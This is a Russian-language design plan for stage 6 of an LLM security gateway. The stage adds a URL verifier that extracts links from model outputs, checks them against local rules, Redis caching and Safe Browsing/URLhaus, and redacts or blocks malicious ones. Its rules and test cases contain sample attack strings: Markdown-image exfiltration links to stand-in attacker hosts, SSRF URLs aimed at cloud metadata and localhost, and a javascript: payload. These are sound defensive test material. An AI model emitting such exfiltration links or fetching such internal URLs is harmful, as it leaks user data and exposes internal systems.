# Этап 6 (Дополнительное №2): Интеграция с внешними сервисами проверки ссылок (URL Verifier)

* **Порядок выполнения:** 6 из 8.
* **Зависимости (Preconditions):** завершены Этапы 1–5 (`SecurityPipeline`, Post-LLM стадия, `httpx.AsyncClient`, пул Redis).
* **Бюджет задержки:**
  * Локальная проверка + попадание в Redis-кэш: $< 2\text{ ms}$.
  * Промах кэша и запрос во внешний Threat Intel API: жёсткий таймаут $\le 200\text{ ms}$ (с graceful fallback).
* **Покрытие OWASP LLM:** `LLM05:2025 Improper Output Handling` и `LLM06:2025 Excessive Agency` (защита от фишинга, малвари, SSRF и эксфильтрации данных через Markdown-картинки).
* **Субагент:** `Agent-URL-Verifier`.

---

## 1. Цель и границы этапа

### Что делаем на этом этапе
* Извлекаем из исходящих ответов LLM все ссылки: обычные URL, Markdown-ссылки `[text](url)`, **Markdown-изображения** `![alt](url)` и HTML `href`/`src`.
* Выполняем мгновенный **локальный анализ** ($< 1\text{ ms}$):
  * Блокировка опасных схем (`javascript:`, `vbscript:`, `data:text/html`).
  * Блокировка приватных/metadata IP (`127.0.0.0/8`, `10.0.0.0/8`, `169.254.169.254`, `::1`) — защита агентов от SSRF.
  * Детекция **Markdown Image Data Exfiltration** (`![](https://evil.tld/log?leak=...)`).
  * Проверка allowlist/denylist доменов из политики.
* Интегрируем **внешние сервисы проверки репутации ссылок** (Google Safe Browsing API v4 batch, URLhaus API `abuse.ch`, и детерминированный `MockThreatIntelProvider` для оффлайн-демо) с жёстким таймаутом и **кэшированием вердиктов в Redis**.
* Подключаем `URLVerifierService` в Post-LLM стадию `SecurityPipeline` (параллельно или в связке с `PIIMasker`).

### Чего НЕ делаем на этом этапе
* Не скачиваем сами целевые страницы по найденным URL (чтобы сам шлюз не стал вектором SSRF!). Проверяем только через локальные правила и репутационные Threat Intel API.

---

## 2. Затрагиваемые файлы

* `services/gateway/app/modules/url_verifier/__init__.py`
* `services/gateway/app/modules/url_verifier/extractor.py` — парсер URL / Markdown-ссылок / Markdown-картинок и локальные эвристики безопасности.
* `services/gateway/app/modules/url_verifier/cache.py` — Redis-кэш вердиктов (`urlcheck:{sha256}`).
* `services/gateway/app/modules/url_verifier/providers.py` — `ExternalURLChecker` + реализации (`GoogleSafeBrowsingProvider`, `URLhausProvider`, `MockThreatIntelProvider`).
* `services/gateway/app/modules/url_verifier/service.py` — `URLVerifierService` (реализация `URLVerifierProtocol`) + санитизация/обезвреживание текста.
* `services/gateway/app/config.py` и `.env.example` — переменные `URL_CHECK_PROVIDER`, `SAFE_BROWSING_API_KEY`, `URL_CHECK_TIMEOUT_MS`.
* `services/gateway/app/main.py` — подключение `URLVerifierService`.
* `services/tests/unit/test_url_verifier.py`.

---

## 3. Пошаговый план разработки

### Шаг 6.1. Экстрактор и локальные правила (`extractor.py`, latency $< 1\text{ ms}$)
1. Ввести модель `ExtractedURL(raw: str, normalized: str, start: int, end: int, kind: Literal["plain", "markdown_link", "markdown_image", "html"])`.
2. Извлекать с точными позициями `(start, end)` в тексте:
   * Markdown-картинки: `!\[[^\]]*\]\(([^)\s]+)(?:\s+"[^"]*")?\)` (`kind="markdown_image"`).
   * Markdown-ссылки: `(?<!!)\[[^\]]*\]\(([^)\s]+)(?:\s+"[^"]*")?\)` (`kind="markdown_link"`).
   * HTML-атрибуты `href="..."` / `src="..."`.
   * Обычные URL `https?://[^\s<>"'\)\]]+` (с аккуратной обрезкой завершающих знаков препинания `.`, `,`, `;`, `)`).
3. Нормализация: `urllib.parse.urlsplit`, lower-case схемы и хоста, удаление фрагмента `#...`.
4. Функция `check_local_rules(item: ExtractedURL, policy: URLVerifierPolicy) -> LocalCheckResult`:
   * **Опасная схема:** `javascript:`, `vbscript:`, `data:` -> `malicious` (`reason="dangerous_scheme"`).
   * **SSRF / приватные IP:** парсинг хоста через `ipaddress.ip_address` (если хост — IP); проверка `is_private or is_loopback or is_link_local or is_reserved` (ловит `127.0.0.1`, `169.254.169.254`, `10.x.x.x`, `[::1]`) -> `malicious` (`reason="ssrf_private_ip"`).
   * **Markdown Image Data Exfiltration:** если `kind == "markdown_image"`, домен не в `policy.allowed_domains`, и в URL есть query-параметры (`?key=val`) или подозрительно длинный path (> 64 символов) -> `malicious` (`reason="markdown_image_exfiltration"`).
   * **Allowlist / Denylist:** доверенные домены из `policy.allowed_domains` -> мгновенно `safe`; встроенный denylist тестовых/известных опасных доменов -> `malicious`.
   * Иначе -> `unknown` (требует проверки в Redis-кэше / внешнем API).

### Шаг 6.2. Кэш вердиктов в Redis (`cache.py`)
1. Ключ: `urlcheck:{sha256(normalized_url)[:32]}`.
2. Батч-чтение `MGET` (или `pipeline`) сразу для всех уникальных `unknown` URL в ответе (1 RTT в Redis).
3. TTL записи:
   * Для `safe`: `3600s` (1 час).
   * Для `malicious`: `86400s` (24 часа).
   * Для `timeout`/`error`: не кэшировать (или короткий TTL `30s`), чтобы не залипать в ошибке.

### Шаг 6.3. Провайдеры внешней проверки (`providers.py`)
1. Интерфейс `ExternalURLChecker.check_batch(urls: list[str], timeout_ms: int) -> dict[str, ThreatVerdict]`.
2. Реализации (все используют общий `httpx.AsyncClient` из `lifespan` с жёстким `timeout=timeout_ms / 1000`):
   * **`GoogleSafeBrowsingProvider`:** `POST https://safebrowsing.googleapis.com/v4/threatMatches:find?key=...` — проверяет до 500 URL за 1 HTTP-запрос (типы угроз: `MALWARE`, `SOCIAL_ENGINEERING`, `UNWANTED_SOFTWARE`).
   * **`URLhausProvider`:** асинхронная проверка через `https://urlhaus-api.abuse.ch/v1/url/` (параллельно с семафором/ограничением до 5 URL на ответ, бесплатно и удобно на хакатоне).
   * **`MockThreatIntelProvider`:** детерминированный оффлайн-провайдер для CI и демо без интернета/ключей (распознаёт `malware.testing.google.test`, `phishing.demo.local`, `evil-exfil.test` как `malicious`, остальные как `safe`).
3. Выбор провайдера по `URL_CHECK_PROVIDER=mock|google_safe_browsing|urlhaus` (автоматический fallback на `mock`, если выбран `google_safe_browsing`, но `SAFE_BROWSING_API_KEY` не задан, с предупреждением в лог при старте).

### Шаг 6.4. Оркестрация и санитизация ответа (`service.py`)
1. Порядок для текста ответа:
   * Извлечь URL -> если ссылок нет, мгновенный выход ($< 0.1\text{ ms}$).
   * Прогнать локальные правила -> для `unknown` проверить Redis-кэш -> для промахов кэша вызвать внешний провайдер с `asyncio.wait_for(..., timeout=timeout_ms / 1000)`.
   * При таймауте/ошибке внешнего API: не падать с `500`! Записать метрику `verdict="timeout"`, пометить как `suspicious` (или пропустить при `fail_open`, либо обезвредить при `strict`).
   * В `BackgroundTasks` (или быстро асинхронно) сохранить новые вердикты в Redis-кэш.
2. Действия при обнаружении `malicious` по `ctx.policy.url_verifier.action`:
   * `redact` (дефолт): заменить опасный URL/картинку на `[BLOCKED_MALICIOUS_URL: {reason}]` за один проход $O(N)$ (сохраняя остальной текст ответа).
   * `block`: вернуть решение `block` (`403`) — весь ответ блокируется.
   * `audit`: записать в аудит и метрики, но не изменять текст.
3. Метрики Prometheus: `gateway_url_checks_total{verdict="safe|malicious|timeout", source="local|cache|external"}`.
4. Добавить детерминированный mock-триггер `[DEMO_URL]` в `core/llm_client.py` (возвращает текст с обычной ссылкой, фишинговой ссылкой `http://phishing.demo.local/login` и Markdown-картинкой эксфильтрации).

---

## 4. Тестирование этапа

В `services/tests/unit/test_url_verifier.py`:
1. Ответ без ссылок -> нулевые изменения, 0 вызовов Redis и внешнего API.
2. Безопасная ссылка -> `safe`, сохраняется в Redis-кэш; повторный запрос отдаётся из кэша без вызова провайдера.
3. Фишинговая ссылка (через mock провайдер) -> в режиме `redact` заменяется на `[BLOCKED_MALICIOUS_URL: ...]`, в режиме `block` возвращает `action="block"`.
4. Markdown-эксфильтрация `![leak](https://attacker.tld/img?secret=12345)` -> мгновенно вырезается локальным правилом.
5. SSRF-ссылка `http://169.254.169.254/latest/meta-data/` и `http://127.0.0.1:8001/ready` -> мгновенно блокируется локальным правилом.
6. Схема `javascript:alert(1)` в Markdown-ссылке -> блокируется.
7. Таймаут внешнего API -> graceful fallback, ответ не падает с `500`, инкрементируется метрика `timeout`.

---

## 5. Exit Gate (критерии перехода к Этапу 7)

```bash
make lint && make check && make test && make lock-check && make security
# Проверка через запущенный стенд с триггером [DEMO_URL]:
curl -s -X POST http://127.0.0.1:8000/v1/chat/completions \
  -H 'Content-Type: application/json' \
  -d '{"messages":[{"role":"user","content":"[DEMO_URL] дай ссылки"}],"model":"mock"}'
# Ожидается: фишинговая ссылка и Markdown-картинка заменены на [BLOCKED_MALICIOUS_URL: ...], безопасная ссылка оставлена
```
После успешного прогона — коммит и переход к `docs/plan/07_dynamic_guardrails.md`.

---

## 6. Промпт для субагента `Agent-URL-Verifier`

```text
Ты — субагент Agent-URL-Verifier в проекте cyber-vakhtyor (FastAPI Gateway + Redis).
Этапы 1–5 уже завершены. Сейчас выполняется строго Этап 6 по файлу docs/plan/06_url_verifier.md.

Твоя задача:
1. В services/gateway/app/modules/url_verifier/ реализуй:
   - extractor.py: извлечение plain URL, Markdown-ссылок, Markdown-картинок и HTML href/src + локальные правила (< 1 ms): опасные схемы (javascript:, data:), SSRF приватные/metadata IP (127.0.0.1, 169.254.169.254 и др.), Markdown Image Data Exfiltration, allowlist/denylist.
   - cache.py: батч-кэширование вердиктов URL в Redis (TTL 1h safe, 24h malicious).
   - providers.py: асинхронные провайдеры внешней проверки (GoogleSafeBrowsingProvider batch API v4, URLhausProvider, MockThreatIntelProvider для оффлайн-демо) поверх общего httpx.AsyncClient с жёстким таймаутом URL_CHECK_TIMEOUT_MS (дефолт 200 ms).
   - service.py: URLVerifierService (реализация URLVerifierProtocol) с режимами redact/block/audit, graceful fallback при таймауте внешнего API и Prometheus-метриками.
2. Подключи URLVerifierService в services/gateway/app/main.py, добавь env-переменные в config.py и .env.example, добавь детерминированный mock-триггер [DEMO_URL] в core/llm_client.py.
3. Напиши unit-тесты в services/tests/unit/test_url_verifier.py (safe+cache hit, malicious redact/block, Markdown exfiltration, SSRF IP, javascript:, external API timeout).
4. Проверь make lint, make check, make test, make lock-check, make security.
```